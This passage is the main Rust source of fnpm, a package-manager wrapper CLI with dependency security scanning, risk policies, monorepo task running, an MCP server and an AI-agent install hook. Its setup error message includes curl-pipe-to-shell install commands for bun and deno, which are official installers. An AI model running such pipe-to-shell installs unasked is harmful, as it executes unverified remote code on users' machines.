use anyhow::{anyhow, Result};
use clap::{Parser, Subcommand};
use colored::*;
use inquire::Select;
use std::fs;
use std::path::Path;
use std::process::Command;

pub mod adapt;
pub mod adapter;
pub mod affected;
pub mod agent_hook;
pub mod ai_review;
pub mod ast_analyzer;
pub mod ast_debug;
pub mod ast_security_analyzer;
pub mod config;
pub mod detector;
pub mod doctor;
pub mod drama_animation;
pub mod exec_intercept;
pub mod hooks;
pub mod lockfile_diff;
pub mod mcp;
pub mod nx_workspace;
pub mod output;
pub mod package_manager;
pub mod package_managers;
pub mod release_age;
pub mod remote_cache;
pub mod report;
pub mod security;
pub mod task_cache;
pub mod task_pipeline;
pub mod task_runner;
pub mod ui;
pub mod workspace;
pub mod workspace_audit;
mod workspace_cli;
pub mod workspace_deps;
use config::Config;
use detector::{cleanup_environment, detect_project_state};
use doctor::run_doctor;
use hooks::HookManager;
use package_manager::create_package_manager;
use report::{Decision, ReportContext};
use security::{PackageAudit, RiskLevel, SecurityScanner};
use workspace::Workspace;

#[derive(Parser)]
#[command(
    author,
    version,
    about = "fnpm: Pick one and shut up. npm, yarn, pnpm... it's all 💩 anyway."
)]
struct Cli {
    #[command(subcommand)]
    command: Commands,
    /// Print the result as one JSON document on stdout (human output goes to stderr)
    #[arg(long, global = true)]
    json: bool,
    /// Never prompt: decide by the risk policy and block anything above it
    #[arg(long, short = 'y', global = true)]
    yes: bool,
}

fn main() -> Result<()> {
    // Check if we're being called from a hook to avoid CLI parsing issues
    if let Ok(bypass) = std::env::var("FNPM_BYPASS_CLI") {
        if bypass == "1" {
            return finish(execute_bypass_mode());
        }
    }

    // Check for help before parsing to show custom help
    let args: Vec<String> = std::env::args().collect();
    // Only top-level help is custom; `fnpm add --help` keeps clap's per-command
    // help so scripts and agents can discover each command's flags.
    if args.len() <= 1 || matches!(args[1].as_str(), "--help" | "-h") {
        show_custom_help();
        return Ok(());
    }

    let cli = Cli::parse();
    output::set_json(cli.json);
    output::set_assume_yes(cli.yes);

    finish(run_command(cli.command))
}

/// Print a failed command's error and exit with a stable code:
/// 2 when a security policy blocked it, 1 for any other failure.
fn finish(result: Result<()>) -> Result<()> {
    let Err(e) = result else {
        return Ok(());
    };
    if e.to_string() == "Installation cancelled by user" {
        eprintln!("{}", "❌ Installation cancelled by user".red());
        std::process::exit(output::EXIT_ERROR);
    }
    if !(output::is_blocked(&e) && output::block_shown()) {
        eprintln!("{} {:#}", "Error:".red().bold(), e);
    }
    let code = if output::is_blocked(&e) {
        output::EXIT_BLOCKED
    } else {
        output::EXIT_ERROR
    };
    std::process::exit(code);
}

fn run_command(command: Commands) -> Result<()> {
    // Note: Shell aliases are now created by the HookManager during setup
    // The old create_shell_aliases() function is deprecated

    match command {
        Commands::Setup {
            package_manager,
            no_hooks,
        } => setup_package_manager(package_manager, no_hooks)?,
        Commands::Install { package } => execute_install(package)?,
        Commands::Scan {
            prod_only,
            depth,
            full_report,
            save_report,
            max_risk,
            recursive,
            filter,
            affected,
            base,
            head,
        } => {
            if recursive || affected || !filter.is_empty() {
                workspace_cli::scan(workspace_cli::ScanArgs {
                    recursive,
                    filter,
                    prod_only,
                    depth,
                    full_report,
                    save_report,
                    max_risk,
                    changes: workspace_cli::ChangeArgs {
                        affected,
                        base,
                        head,
                    },
                })?
            } else if head.is_some() {
                return Err(anyhow!("--head needs --recursive, --filter or --affected"));
            } else {
                execute_scan_installed(prod_only, depth, full_report, save_report, max_risk)?
            }
        }
        Commands::Add {
            package,
            dev,
            global,
            no_audit,
            full_report,
            save_report,
            adapter,
            dry_run,
            max_risk,
            filter,
            workspace_root,
        } => execute_add(
            package,
            AddOptions {
                dev,
                global,
                no_audit,
                full_report,
                save_report,
                adapter,
                dry_run,
                max_risk: max_risk.unwrap_or(RiskLevel::Low),
                filter,
                workspace_root,
            },
        )?,
        Commands::Allow {
            package,
            reason,
            any_version,
            list,
            remove,
        } => execute_allow(package, reason, any_version, list, remove)?,
        Commands::Adapt { package, ai } => execute_adapt(&package, ai)?,
        Commands::Remove {
            package,
            filter,
            workspace_root,
        } => execute_remove(package, filter, workspace_root)?,
        Commands::New {
            dir,
            from,
            name,
            with,
            no_install,
            dry_run,
            args,
        } => execute_new(NewArgs {
            dir,
            from,
            name,
            with,
            no_install,
            dry_run,
            args,
        })?,
        Commands::Cache => execute_cache()?,
        Commands::Run {
            script,
            recursive,
            filter,
            concurrency,
            parallel,
            no_bail,
            dry_run,
            cache,
            with_deps,
            only,
            affected,
            base,
            head,
        } => {
            if recursive || affected || !filter.is_empty() || !with_deps.is_empty() {
                // `--with-deps` alone: the package in the current directory.
                let filter = if !recursive && !affected && filter.is_empty() {
                    vec![".".to_string()]
                } else {
                    filter
                };
                workspace_cli::run(
                    script,
                    workspace_cli::RunArgs {
                        filter,
                        concurrency,
                        parallel,
                        bail: !no_bail,
                        dry_run,
                        cache,
                        with_deps,
                        only,
                        changes: workspace_cli::ChangeArgs {
                            affected,
                            base,
                            head,
                        },
                    },
                )?
            } else if parallel
                || no_bail
                || dry_run
                || cache
                || only
                || concurrency.is_some()
                || head.is_some()
            {
                return Err(anyhow!(
                    "--concurrency, --parallel, --no-bail, --dry-run, --cache, --only and --head need --recursive, --filter, --affected or --with-deps"
                ));
            } else {
                execute_run(script)?
            }
        }
        Commands::Graph {
            filter,
            affected,
            base,
            head,
        } => workspace_cli::graph(
            filter,
            workspace_cli::ChangeArgs {
                affected,
                base,
                head,
            },
        )?,
        Commands::List { package } => execute_list(package)?,
        Commands::Update { package } => execute_update(package)?,
        Commands::Clean => execute_clean()?,
        Commands::Hooks { action } => execute_hooks(action)?,
        Commands::Source => execute_source()?,
        Commands::Version => execute_version()?,
        Commands::SelfUpdate => execute_self_update()?,
        Commands::Execute { command, args } => execute_command(command, args)?,
        Commands::Doctor { fix, keep } => run_doctor(fix, keep)?,
        Commands::AstDebug { file, verbose } => ast_debug::execute_ast_debug(file, verbose)?,
        Commands::Mcp => mcp::serve()?,
        Commands::Hook { agent } => execute_agent_hook(agent)?,
    }

    Ok(())
}

fn show_custom_help() {
    println!(
        "{}",
        "fnpm: Pick one and shut up. npm, yarn, pnpm... it's all 💩 anyway."
            .bright_yellow()
            .bold()
    );
    println!();
    println!("{}", "Usage:".green().bold());
    println!("{}", "  fnpm <COMMAND>".bright_white());
    println!();
    println!("{}", "Commands:".green().bold());
    println!(
        "{} {}",
        "  setup".bright_cyan().bold(),
        "Setup the package manager for this project".bright_white()
    );
    println!(
        "{} {}",
        "  install".bright_cyan().bold(),
        "Install project dependencies or a specific package".bright_white()
    );
    println!(
        "{} {}",
        "  add".bright_cyan().bold(),
        "Add a new package to the project dependencies".bright_white()
    );
    println!(
        "{} {}",
        "  adapt".bright_cyan().bold(),
        "Scan project usage of a package and generate a port + adapter for it".bright_white()
    );
    println!(
        "{} {}",
        "  scan".bright_cyan().bold(),
        "Scan installed dependencies for malicious scripts/code".bright_white()
    );
    println!(
        "{} {}",
        "  allow".bright_cyan().bold(),
        "Record a reviewed exception: fnpm allow pkg@1.2.3 --reason \"...\"".bright_white()
    );
    println!(
        "{} {}",
        "  remove".bright_cyan().bold(),
        "Remove a package from the project dependencies".bright_white()
    );
    println!(
        "{} {}",
        "  cache".bright_cyan().bold(),
        "Display information about the npm cache".bright_white()
    );
    println!(
        "{} {}",
        "  run".bright_cyan().bold(),
        "Run a script; -r/--filter runs it across a monorepo in dependency order".bright_white()
    );
    println!(
        "{} {}",
        "  graph".bright_cyan().bold(),
        "Show the monorepo's workspace packages and build order".bright_white()
    );
    println!(
        "{} {}",
        "  new".bright_cyan().bold(),
        "Create a workspace package in a monorepo (--from vite runs create-vite, audited)"
            .bright_white()
    );
    println!(
        "{} {}",
        "  list".bright_cyan().bold(),
        "List installed packages".bright_white()
    );
    println!(
        "{} {}",
        "  update".bright_cyan().bold(),
        "Update packages to their latest version".bright_white()
    );
    println!(
        "{} {}",
        "  clean".bright_cyan().bold(),
        "Clean package manager cache".bright_white()
    );
    println!(
        "{} {}",
        "  hooks".bright_cyan().bold(),
        "Create command hooks for seamless package manager integration".bright_white()
    );
    println!(
        "{} {}",
        "  source".bright_cyan().bold(),
        "Source FNPM shell integration for the current directory".bright_white()
    );
    println!(
        "{} Execute a command using the package manager's executor ({}, {}, {}, {})",
        "  dlx".bright_cyan().bold(),
        "npx".bright_magenta(),
        "pnpm dlx".bright_magenta(),
        "yarn dlx".bright_magenta(),
        "bunx".bright_magenta()
    );
    println!(
        "{} {}",
        "  doctor".bright_cyan().bold(),
        "Check system health and fix package manager conflicts (--fix)".bright_white()
    );
    println!(
        "{} {}",
        "  mcp".bright_cyan().bold(),
        "Run an MCP server on stdio for AI agents (claude mcp add fnpm -- fnpm mcp)".bright_white()
    );
    println!(
        "{} {}",
        "  ast-debug".bright_cyan().bold(),
        "Analyze a JavaScript file with the AST security analyzer".bright_white()
    );
    println!(
        "{} {}",
        "  version".bright_cyan().bold(),
        "Show detailed version information".bright_white()
    );
    println!(
        "{} {}",
        "  self-update".bright_cyan().bold(),
        "Update FNPM to the latest version".bright_white()
    );
    println!();
    println!("{}", "Options:".green().bold());
    println!(
        "{} {}",
        "  -h, --help".bright_cyan().bold(),
        "Print help".bright_white()
    );
    println!(
        "{} {}",
        "  -V, --version".bright_cyan().bold(),
        "Print version".bright_white()
    );
    println!(
        "{} {}",
        "  --json".bright_cyan().bold(),
        "Print the result as JSON on stdout (for scripts and AI agents)".bright_white()
    );
    println!(
        "{} {}",
        "  -y, --yes".bright_cyan().bold(),
        "Never prompt: block anything above --max-risk instead of asking".bright_white()
    );
    println!();
    println!("{}", "Examples:".green().bold());
    println!(
        "  {} {}",
        "fnpm dlx create-react-app my-app".bright_yellow(),
        "# Create a new React app".bright_black()
    );
    println!(
        "  {} {}",
        "fnpm dlx typescript --version".bright_yellow(),
        "# Check TypeScript version".bright_black()
    );
    println!(
        "  {} {}",
        "fnpm dlx @angular/cli new my-project".bright_yellow(),
        "# Create a new Angular project".bright_black()
    );
    println!();
    println!(
        "{} {} {}",
        "⭐".bright_yellow(),
        "Like fnpm? Give us a star on GitHub:".bright_white(),
        "https://github.com/ideascoldigital/fnpm"
            .bright_cyan()
            .underline()
    );
}

#[derive(Subcommand)]
enum Commands {
    /// Setup the package manager for this project
    #[command(about = "Setup the package manager for this project", name = "setup")]
    Setup {
        #[arg(help = "Package manager to use (npm, yarn, pnpm, bun, deno)")]
        package_manager: Option<String>,
        #[arg(long = "no-hooks", help = "Skip creating command hooks")]
        no_hooks: bool,
    },
    /// Install dependencies
    #[command(
        about = "Install project dependencies or a specific package",
        name = "install",
        alias = "i"
    )]
    Install {
        #[arg(default_value = "")]
        package: String,
    },
    /// Add a package as a dependency
    #[command(
        about = "Add a new package to the project dependencies",
        name = "add",
        alias = "a"
    )]
    Add {
        #[arg(required = true)]
        package: Vec<String>,
        #[arg(
            short = 'D',
            long = "dev",
            help = "Add package as development dependency"
        )]
        dev: bool,
        #[arg(short = 'g', long = "global", help = "Add package globally")]
        global: bool,
        #[arg(long = "no-audit", help = "Skip security audit (not recommended)")]
        no_audit: bool,
        #[arg(
            long = "full-report",
            help = "Show complete security report without limits"
        )]
        full_report: bool,
        #[arg(
            long = "save-report",
            help = "Save detailed security report to JSON file"
        )]
        save_report: Option<String>,
        #[arg(
            long = "adapter",
            help = "Generate an anti-corruption barrel adapter after install (skips the prompt)"
        )]
        adapter: bool,
        #[arg(
            long = "dry-run",
            help = "Audit only: report the findings without installing"
        )]
        dry_run: bool,
        #[arg(
            long = "max-risk",
            value_name = "LEVEL",
            help = "Highest risk accepted without review: safe, low (default), medium, high, critical"
        )]
        max_risk: Option<RiskLevel>,
        #[arg(
            short = 'F',
            long = "filter",
            value_name = "SELECTOR",
            help = "Monorepo: add to these workspace packages (same syntax as fnpm run --filter); repeatable. Inside a member, that member is the default"
        )]
        filter: Vec<String>,
        #[arg(
            short = 'w',
            long = "workspace-root",
            conflicts_with = "filter",
            help = "Monorepo: add to the workspace root's package.json, even from inside a member"
        )]
        workspace_root: bool,
    },
    /// Record a reviewed exception so a package's findings stop blocking installs
    #[command(
        about = "Accept the reviewed findings of a package (fnpm allow pkg@1.2.3 --reason ...)",
        name = "allow"
    )]
    Allow {
        #[arg(help = "Package and exact reviewed version, e.g. detect-libc@2.1.2")]
        package: Option<String>,
        #[arg(long, help = "Why the findings are acceptable (required when adding)")]
        reason: Option<String>,
        #[arg(
            long = "any-version",
            help = "Cover every version, not just the reviewed one (future releases skip review)"
        )]
        any_version: bool,
        #[arg(long, help = "List the recorded exceptions")]
        list: bool,
        #[arg(long, help = "Remove the exception(s) for the package")]
        remove: bool,
    },
    /// Generate an anti-corruption layer (port + adapter) from actual usage
    #[command(
        about = "Scan project usage of a package and generate a port + adapter for it",
        name = "adapt"
    )]
    Adapt {
        #[arg(required = true)]
        package: String,
        #[arg(
            long = "ai",
            help = "Review the generated layer with a local Ollama model (advisory only, requires Ollama running)"
        )]
        ai: bool,
    },
    /// Scan installed dependencies
    #[command(
        about = "Scan installed dependencies for malicious scripts and suspicious code",
        name = "scan"
    )]
    Scan {
        #[arg(long = "prod-only", help = "Skip devDependencies during the scan")]
        prod_only: bool,
        #[arg(
            long = "depth",
            help = "Maximum depth for transitive dependency scan (0-5). Defaults to config transitive_scan_depth"
        )]
        depth: Option<usize>,
        #[arg(
            long = "full-report",
            help = "Show complete security report without limits"
        )]
        full_report: bool,
        #[arg(
            long = "save-report",
            help = "Save detailed security report to JSON file"
        )]
        save_report: Option<String>,
        #[arg(
            long = "max-risk",
            value_name = "LEVEL",
            help = "Exit with code 2 if any installed package is above this risk level"
        )]
        max_risk: Option<RiskLevel>,
        #[arg(
            short = 'r',
            long = "recursive",
            visible_alias = "all",
            help = "Monorepo: audit what every workspace package depends on"
        )]
        recursive: bool,
        #[arg(
            short = 'F',
            long = "filter",
            value_name = "SELECTOR",
            help = "Monorepo: audit the dependencies of these workspace packages (same syntax as fnpm run --filter); repeatable"
        )]
        filter: Vec<String>,
        #[arg(
            long,
            help = "Monorepo: only packages changed since --base, and the packages that depend on them"
        )]
        affected: bool,
        #[arg(
            long,
            value_name = "REF",
            requires = "affected",
            help = "Git ref --affected compares with (default: the PR target on GitHub Actions, else main/master)"
        )]
        base: Option<String>,
        #[arg(
            long,
            value_name = "REF",
            help = "Compare --affected and [ref] selectors with this commit instead of the working tree"
        )]
        head: Option<String>,
    },
    /// Remove a package
    #[command(
        about = "Remove packages from the project dependencies",
        name = "remove",
        alias = "uninstall",
        alias = "rm"
    )]
    Remove {
        #[arg(required = true)]
        package: Vec<String>,
        #[arg(
            short = 'F',
            long = "filter",
            value_name = "SELECTOR",
            help = "Monorepo: remove from these workspace packages (same syntax as fnpm run --filter); repeatable. Inside a member, that member is the default"
        )]
        filter: Vec<String>,
        #[arg(
            short = 'w',
            long = "workspace-root",
            conflicts_with = "filter",
            help = "Monorepo: remove from the workspace root's package.json, even from inside a member"
        )]
        workspace_root: bool,
    },
    /// Create a workspace package
    #[command(
        about = "Monorepo: create a workspace package, empty or with a create-* scaffolder",
        name = "new"
    )]
    New {
        #[arg(help = "Directory of the new package, e.g. apps/admin")]
        dir: String,
        #[arg(
            long,
            value_name = "SCAFFOLDER",
            help = "Scaffold it with a create-* package, audited first (like npm init: vite runs create-vite)"
        )]
        from: Option<String>,
        #[arg(
            long,
            help = "Package name (default: the directory name, under the scope most workspace packages share)"
        )]
        name: Option<String>,
        #[arg(
            long = "with",
            value_name = "PACKAGE",
            value_delimiter = ',',
            help = "Workspace packages it depends on, linked; repeatable or comma-separated"
        )]
        with: Vec<String>,
        #[arg(
            long = "no-install",
            help = "Do not install afterwards (the workspace links appear on the next install)"
        )]
        no_install: bool,
        #[arg(long = "dry-run", help = "Print the plan without creating anything")]
        dry_run: bool,
        #[arg(last = true, help = "Arguments for the scaffolder, after --")]
        args: Vec<String>,
    },
    /// Show npm cache information
    #[command(about = "Display information about the npm cache", name = "cache")]
    Cache,
    /// Run a script defined in package.json
    #[command(
        about = "Run a script from package.json or list available scripts",
        name = "run",
        alias = "r"
    )]
    Run {
        #[arg(help = "Script name to run. If not provided, lists all available scripts")]
        script: Option<String>,
        #[arg(
            short = 'r',
            long = "recursive",
            visible_alias = "all",
            help = "Run the script in every workspace package, dependencies first"
        )]
        recursive: bool,
        #[arg(
            short = 'F',
            long = "filter",
            value_name = "SELECTOR",
            help = "Workspace packages to run in (pnpm syntax: name, @scope/*, ./dir, name..., ...name, !name); repeatable"
        )]
        filter: Vec<String>,
        #[arg(
            long,
            value_name = "N",
            help = "Tasks to run at the same time (default: number of CPUs; 1 keeps the terminal)"
        )]
        concurrency: Option<usize>,
        #[arg(
            long,
            help = "Ignore the dependency order and start every task at once"
        )]
        parallel: bool,
        #[arg(
            long = "no-bail",
            help = "Keep running independent tasks after a failure"
        )]
        no_bail: bool,
        #[arg(long = "dry-run", help = "Print the plan without running anything")]
        dry_run: bool,
        #[arg(
            long,
            help = "Restore tasks whose inputs did not change from the local cache, and cache successful ones"
        )]
        cache: bool,
        #[arg(
            long = "with-deps",
            value_name = "SCRIPT",
            value_delimiter = ',',
            conflicts_with = "parallel",
            help = "First run these scripts in the packages each task depends on (like dependsOn: [\"^build\"]); repeatable or comma-separated"
        )]
        with_deps: Vec<String>,
        #[arg(
            long,
            help = "Ignore the task dependencies (dependsOn) in turbo.json / nx.json; --with-deps still applies"
        )]
        only: bool,
        #[arg(
            long,
            help = "Only packages changed since --base, and the packages that depend on them"
        )]
        affected: bool,
        #[arg(
            long,
            value_name = "REF",
            requires = "affected",
            help = "Git ref --affected compares with (default: the PR target on GitHub Actions, else main/master)"
        )]
        base: Option<String>,
        #[arg(
            long,
            value_name = "REF",
            help = "Compare --affected and [ref] selectors with this commit instead of the working tree"
        )]
        head: Option<String>,
    },
    /// Show the workspace packages and how they depend on each other
    #[command(
        about = "Show the monorepo's workspace packages, their dependencies and the build order",
        name = "graph"
    )]
    Graph {
        #[arg(
            short = 'F',
            long = "filter",
            value_name = "SELECTOR",
            help = "Only these packages (same syntax as fnpm run --filter); repeatable"
        )]
        filter: Vec<String>,
        #[arg(
            long,
            help = "Only packages changed since --base, and the packages that depend on them"
        )]
        affected: bool,
        #[arg(
            long,
            value_name = "REF",
            requires = "affected",
            help = "Git ref --affected compares with (default: the PR target on GitHub Actions, else main/master)"
        )]
        base: Option<String>,
        #[arg(
            long,
            value_name = "REF",
            help = "Compare --affected and [ref] selectors with this commit instead of the working tree"
        )]
        head: Option<String>,
    },
    /// List installed packages
    #[command(about = "List installed packages", name = "list", alias = "ls")]
    List {
        #[arg(help = "Package name to search for")]
        package: Option<String>,
    },
    /// Update packages to their latest version
    #[command(
        about = "Update packages to their latest version",
        name = "update",
        alias = "up"
    )]
    Update {
        #[arg(help = "Package name to update. If not provided, updates all packages")]
        package: Option<String>,
    },
    /// Clean package manager cache
    #[command(about = "Clean package manager cache", name = "clean")]
    Clean,
    /// Create command hooks for the configured package manager
    #[command(
        about = "Create command hooks for seamless package manager integration",
        name = "hooks"
    )]
    Hooks {
        #[command(subcommand)]
        action: Option<HookAction>,
    },
    /// Source FNPM shell integration if available
    #[command(
        about = "Source FNPM shell integration for the current directory",
        name = "source"
    )]
    Source,
    /// Show detailed version information
    #[command(about = "Show detailed version information", name = "version")]
    Version,
    /// Update FNPM to the latest version
    #[command(about = "Update FNPM to the latest version", name = "self-update")]
    SelfUpdate,
    /// Execute a command using the package manager's executor (equivalent to npx)
    #[command(
        about = "Execute a command using the package manager's executor (npx, pnpm dlx, yarn dlx, bunx)",
        name = "dlx"
    )]
    Execute {
        #[arg(required = true, help = "Command to execute")]
        command: String,
        #[arg(help = "Arguments to pass to the command")]
        args: Vec<String>,
    },
    /// Check system health and package manager availability
    #[command(
        about = "Check system health and package manager availability",
        name = "doctor"
    )]
    Doctor {
        #[arg(
            long = "fix",
            help = "Fix issues by removing unwanted lockfiles and keeping only the specified package manager"
        )]
        fix: bool,
        #[arg(
            long = "keep",
            help = "Package manager to keep when using --fix (npm, yarn, pnpm, bun, deno)"
        )]
        keep: Option<String>,
    },
    /// Serve fnpm's tools to AI agents over the Model Context Protocol (stdio)
    #[command(
        about = "Run an MCP server on stdio so AI agents can audit and install packages",
        name = "mcp"
    )]
    Mcp,
    /// Hooks for AI coding agents, called by the agent itself (see docs/CLAUDE_CODE.md)
    #[command(
        about = "Agent hook: read a pending tool call on stdin and print a decision",
        name = "hook",
        hide = true
    )]
    Hook {
        #[command(subcommand)]
        agent: AgentHook,
    },
    /// Debug AST analysis for a JavaScript file
    #[command(
        about = "Show AST analysis and security issues for a JavaScript file",
        name = "ast-debug"
    )]
    AstDebug {
        #[arg(
            required = true,
            help = "Path to JavaScript/TypeScript file to analyze"
        )]
        file: String,
        #[arg(long = "verbose", short = 'v', help = "Show detailed AST information")]
        verbose: bool,
    },
}

#[derive(Subcommand)]
enum HookAction {
    /// Create or update hooks
    #[command(name = "create")]
    Create,
    /// Remove existing hooks
    #[command(name = "remove")]
    Remove,
    /// Show hook status and setup instructions
    #[command(name = "status")]
    Status,
}

#[derive(Subcommand)]
enum AgentHook {
    /// Claude Code PreToolUse hook: deny direct package-manager installs
    #[command(name = "claude-code")]
    ClaudeCode,
}

/// Run an agent hook. Reads the hook payload from stdin and prints at most
/// one decision document on stdout. Always succeeds: a broken hook must not
/// break the agent, so unreadable input means "no opinion".
fn execute_agent_hook(agent: AgentHook) -> Result<()> {
    use std::io::Read;
    match agent {
        AgentHook::ClaudeCode => {
            if agent_hook::disabled_by_env() {
                return Ok(());
            }
            let mut input = String::new();
            if std::io::stdin()
                .take(4 * 1024 * 1024)
                .read_to_string(&mut input)
                .is_err()
            {
                return Ok(());
            }
            let opts = agent_hook::Options::from_env();
            if let Some(line) = agent_hook::claude_code_pre_tool_use(&input, &opts) {
                println!("{line}");
            }
        }
    }
    Ok(())
}

/// Get the package manager associated with a lockfile
fn get_pm_from_lockfile(lockfile: &str) -> Option<&str> {
    match lockfile {
        "package-lock.json" => Some("npm"),
        "yarn.lock" => Some("yarn"),
        "pnpm-lock.yaml" => Some("pnpm"),
        "bun.lockb" | "bun.lock" => Some("bun"),
        "deno.lock" => Some("deno"),
        _ => None,
    }
}

/// Check if a package manager is installed
fn is_pm_installed(pm: &str) -> bool {
    let check_command = match pm {
        "npm" => "npm",
        "yarn" => "yarn",
        "pnpm" => "pnpm",
        "bun" => "bun",
        "deno" => "deno",
        _ => return false,
    };

    Command::new(check_command)
        .arg("--version")
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .map(|s| s.success())
        .unwrap_or(false)
}

/// Sync the target lockfile after an operation
fn sync_target_lockfile(config: &Config) -> Result<()> {
    if let Some(target_lockfile) = config.get_target_lockfile() {
        if let Some(target_pm) = get_pm_from_lockfile(target_lockfile) {
            // Skip sync if we're already inside a hook to prevent infinite loops
            if std::env::var("FNPM_HOOK_ACTIVE").is_ok() {
                return Ok(());
            }

            say!(
                "\n{} {}",
                "🔄 Syncing target lockfile:".cyan().bold(),
                target_lockfile.bright_white()
            );

            // Lockfile-only where the manager supports it, never running
            // lifecycle scripts, and with the same release-age cutoff as the
            // real install so the synced lockfile cannot pull in fresh versions.
            let age_args =
                package_manager::release_age_args(config, target_pm, target_pm).unwrap_or_default();
            let status = match target_pm {
                "npm" => Command::new(package_manager::node_tool("npm"))
                    .args(["install", "--package-lock-only", "--ignore-scripts"])
                    .args(&age_args)
                    .env("FNPM_HOOK_ACTIVE", "1")
                    .status()?,
                "yarn" => {
                    // Yarn 1.x has issues with node_modules from other PMs
                    // Temporarily rename it during sync
                    let node_modules = Path::new("node_modules");
                    let temp_node_modules = Path::new("node_modules.fnpm-temp");
                    let had_node_modules = node_modules.exists();

                    if had_node_modules {
                        let _ = fs::rename(node_modules, temp_node_modules);
                    }

                    let result = Command::new("yarn")
                        .args([
                            "install",
                            "--pure-lockfile",
                            "--ignore-engines",
                            "--ignore-scripts",
                        ])
                        .env("YARN_ENABLE_SCRIPTS", "false")
                        .env("FNPM_HOOK_ACTIVE", "1")
                        .status();

                    // Restore node_modules
                    if had_node_modules {
                        // Remove yarn's node_modules if it was created
                        if node_modules.exists() {
                            let _ = fs::remove_dir_all(node_modules);
                        }
                        let _ = fs::rename(temp_node_modules, node_modules);
                    }

                    result?
                }
                "pnpm" => Command::new("pnpm")
                    .args(["install", "--lockfile-only", "--ignore-scripts"])
                    .args(&age_args)
                    .env("FNPM_HOOK_ACTIVE", "1")
                    .status()?,
                "bun" => Command::new("bun")
                    .args(["install", "--no-save", "--ignore-scripts"])
                    .args(&age_args)
                    .env("FNPM_HOOK_ACTIVE", "1")
                    .status()?,
                "deno" => Command::new("deno").args(["cache", "--reload"]).status()?,
                _ => {
                    return Err(anyhow!(
                        "Unsupported package manager for sync: {}",
                        target_pm
                    ))
                }
            };

            if !status.success() {
                return Err(anyhow!("Failed to sync target lockfile"));
            }

            // Clean up lockfiles generated by the sync PM that aren't the target or user's PM lockfile
            let user_pm = config.get_package_manager();

            // Lockfiles that might be generated during sync
            let sync_generated_lockfiles = vec!["package-lock.json", "yarn.lock", "pnpm-lock.yaml"];

            for lockfile in sync_generated_lockfiles {
                if lockfile != target_lockfile {
                    // Check if it's the user's PM lockfile
                    let is_user_lockfile = match user_pm {
                        "npm" => lockfile == "package-lock.json",
                        "yarn" => lockfile == "yarn.lock",
                        "pnpm" => lockfile == "pnpm-lock.yaml",
                        "bun" => false, // bun uses bun.lock/bun.lockb, not in this list
                        "deno" => false, // deno uses deno.lock, not in this list
                        _ => false,
                    };

                    if !is_user_lockfile {
                        let lockfile_path = Path::new(lockfile);
                        if lockfile_path.exists() {
                            let _ = fs::remove_file(lockfile_path);
                        }
                    }
                }
            }

            say!(
                "{} {}",
                "✓ Target lockfile updated:".green(),
                target_lockfile.bright_white()
            );
        }
    }
    Ok(())
}

fn setup_package_manager(package_manager: Option<String>, no_hooks: bool) -> Result<()> {
    // 1. Detect project state
    let detection = detect_project_state()?;

    // 2. Determine selected package manager
    let selected = match package_manager {
        Some(pm) => {
            let valid_options = ["npm", "yarn", "pnpm", "bun", "deno"];
            if !valid_options.contains(&pm.as_str()) {
                return Err(anyhow!(
                    "Invalid package manager: {}. Valid options: {}",
                    pm,
                    valid_options.join(", ")
                ));
            }

            // Warn if selection conflicts with detection
            if let Some(docker_pm) = &detection.docker_pm {
                if docker_pm != &pm {
                    println!(
                        "{} Dockerfile uses {} but you selected {}",
                        "⚠️ Warning:".yellow(),
                        docker_pm.cyan(),
                        pm.cyan()
                    );
                }
            }

            pm
        }
        None => resolve_pm_selection(&detection)?,
    };

    println!("\n{} {}", "Selected package manager:".green(), selected);

    // Verify the package manager is installed (skip in test mode)
    if std::env::var("FNPM_TEST_MODE").is_err() && !is_pm_installed(&selected) {
        return Err(anyhow!(
            "{} {} {}\n\n{}\n  {}",
            "❌".red(),
            selected.bright_cyan().bold(),
            "is not installed on your system.".red(),
            "Please install it first:".yellow(),
            match selected.as_str() {
                "npm" => "comes with Node.js - install from https://nodejs.org",
                "yarn" => "npm install -g yarn  OR  https://yarnpkg.com/getting-started/install",
                "pnpm" => "npm install -g pnpm  OR  https://pnpm.io/installation",
                "bun" => "curl -fsSL https://bun.sh/install | bash",
                "deno" => "curl -fsSL https://deno.land/install.sh | sh",
                _ => "check the official documentation for installation instructions",
            }
        ));
    }

    // 3. Handle conflicting or existing lockfiles
    // target_lockfile: lockfile to save in config (only when PM differs from selection)
    // existing_lockfile: lockfile that exists (to exclude from gitignore)
    let multiple_lockfiles = detection.lockfiles.len() > 1;
    let target_lockfile = if multiple_lockfiles {
        // Animate the drama score calculation
        use drama_animation::DramaAnimator;
        let animator = DramaAnimator::new();
        let _drama_score = animator.animate_detection(
            &detection.lockfiles,
            &detection.docker_pm,
            &detection.ci_pm,
        );

        // Ask user which one to keep
        println!(
            "\n{}",
            "Which lockfile should FNPM use as the primary one?"
                .yellow()
                .bold()
        );
        println!(
            "{}",
            "Other lockfiles will be removed to homogenize the environment.".dimmed()
        );

        let lockfile_options: Vec<String> = detection
            .lockfiles
            .iter()
            .map(|(file, pm)| format!("{} ({})", file, pm))
            .collect();

        let selection = Select::new("Select lockfile to keep:", lockfile_options)
            .prompt()
            .map_err(|e| anyhow!(e))?;

        // Extract the lockfile name from selection
        let selected_lockfile = detection
            .lockfiles
            .iter()
            .find(|(file, pm)| format!("{} ({})", file, pm) == selection)
            .map(|(file, _)| file.clone())
            .ok_or_else(|| anyhow!("Invalid selection"))?;

        // Get the PM from the selected lockfile
        let selected_lockfile_pm = get_pm_from_lockfile(&selected_lockfile)
            .ok_or_else(|| anyhow!("Unknown lockfile type"))?;

        println!(
            "\n{}",
            "FNPM will homogenize the environment by removing unused lockfiles and node_modules."
                .yellow()
        );

        // Clean up environment using the selected lockfile's PM
        cleanup_environment(selected_lockfile_pm, &detection.lockfiles)?;

        // If the selected lockfile's PM differs from the user's selected PM, set it as target
        if selected_lockfile_pm != selected {
            Some(selected_lockfile)
        } else {
            None
        }
    } else if let Some((lockfile, pm)) = detection.lockfiles.first() {
        // If only one lockfile exists but it's different from selected
        if pm != &selected {
            println!(
                "\n{} {}",
                "⚠️  Detected existing lockfile:".yellow().bold(),
                lockfile.bright_white()
            );
            println!(
                "{} {} {} {}",
                "   Project uses".bright_white(),
                pm.bright_cyan().bold(),
                "but you selected".bright_white(),
                selected.bright_cyan().bold()
            );
            println!(
                "{}",
                "   FNPM will keep the original lockfile updated".green()
            );
            Some(lockfile.clone())
        } else {
            // Existing lockfile matches selection, no target needed
            None
        }
    } else {
        None
    };

    // Track existing lockfile to exclude from gitignore
    let existing_lockfile = if !multiple_lockfiles {
        detection
            .lockfiles
            .first()
